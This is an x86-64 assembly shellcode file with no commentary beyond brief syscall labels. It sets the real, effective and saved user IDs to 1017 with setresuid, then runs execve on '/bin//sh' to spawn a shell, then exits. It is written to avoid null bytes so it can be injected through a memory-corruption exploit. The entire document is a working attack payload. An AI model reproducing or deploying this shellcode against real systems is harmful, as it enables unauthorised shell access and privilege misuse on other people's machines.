BITS 64

xor rdi, rdi
mov di, 0x3f9
xor rsi, rsi
mov si, 0x3f9
xor rdx, rdx
mov dx, 0x3f9
mov al,0x75
syscall ; setresuid
xor rdx, rdx
mov rbx,0x68732f6e69622fff
shr rbx, 0x8
push  rbx
mov rdi,rsp
xor rax,rax
push rax
push rdi
mov  rsi, rsp
mov  al,0x3b ; execve
syscall 
push 0x1
pop   rdi 
push 0x3c ;exit
pop   rax
syscall